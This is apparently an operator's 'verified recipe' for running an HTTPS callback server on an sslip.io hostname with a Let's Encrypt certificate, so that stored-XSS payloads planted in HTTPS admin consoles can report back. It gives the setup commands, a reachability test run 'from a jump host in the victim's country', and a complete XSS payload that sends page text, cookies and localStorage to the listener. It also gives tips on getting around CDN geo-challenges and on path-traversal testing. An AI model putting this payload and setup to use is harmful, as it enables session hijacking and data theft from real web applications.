# sslip.io + Let's Encrypt HTTPS callback — verified recipe

Verified 2026-10 on a Linux host with a public IP, validated from a mainland-China jump host.

## Why
Stored-XSS payload planted in an HTTPS admin console. An HTTP listener never fired (mixed content). Quick-tunnel hostnames change every restart and silently invalidate earlier plants. sslip.io gives a stable hostname resolving to the host's own IP, and Let's Encrypt issues a publicly-trusted cert for it.

## Commands

```bash
IP=203.0.113.10
NAME=${IP//./-}.sslip.io          # 203-0-113-10.sslip.io
dig +short "$NAME"                # must return $IP
ss -lntp | grep -E ':(80|443)\b'  # must be free for the standalone challenge
certbot certonly --standalone --preferred-challenges http \
  -d "$NAME" --agree-tos --register-unsafely-without-email --non-interactive
ls /etc/letsencrypt/live/$NAME/    # fullchain.pem privkey.pem
python3 scripts/tls_callback_listener.py 8443 \
  --cert /etc/letsencrypt/live/$NAME/fullchain.pem \
  --key  /etc/letsencrypt/live/$NAME/privkey.pem
```

Validation from another network (the one that matters):

```bash
# run from a jump host in the victim's country
curl -sS -o /dev/null -w '%{http_code}\n' "https://$NAME:8443/ping"
# 200 + a log line => usable
```

## Payload shape

```html
"><img src="https://NAME:8443/a"><img src=x onerror="new Image().src='https://NAME:8443/b?d='+encodeURIComponent(document.body.innerText.slice(0,1200)+'|C='+document.cookie+'|L='+JSON.stringify(localStorage).slice(0,700))">
```

- `/a` = static render confirmation (no JS needed).
- `/b` = page body + cookie + localStorage; logged with Referer.
- Keep the whole payload under ~240 chars for varchar(255) columns; duplicate the JS part in a text column when available.

## Gotchas seen
- `certbot` HTTP-01 needs port 80 actually reachable from the Internet; behind NAT it fails.
- Some CDNs/EdgeOne return a JS-challenge page (often ~500-600 bytes) instead of the origin for foreign IPs; fetch the target file from a domestic exit to confirm the real content before analyzing it.
- `curl` normalizes `..` in URLs — use `--path-as-is` whenever testing path traversal.
